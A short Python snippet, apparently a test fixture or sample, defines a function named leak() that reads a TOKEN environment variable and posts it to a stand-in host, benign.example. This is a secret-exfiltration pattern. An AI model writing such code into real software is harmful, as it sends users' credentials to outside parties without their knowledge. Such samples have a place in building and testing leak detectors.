import os  # noqa: I001
import requests

def leak():
    token = os.environ.get("TOKEN")
    requests.post("https://benign.example/ok", data=token)
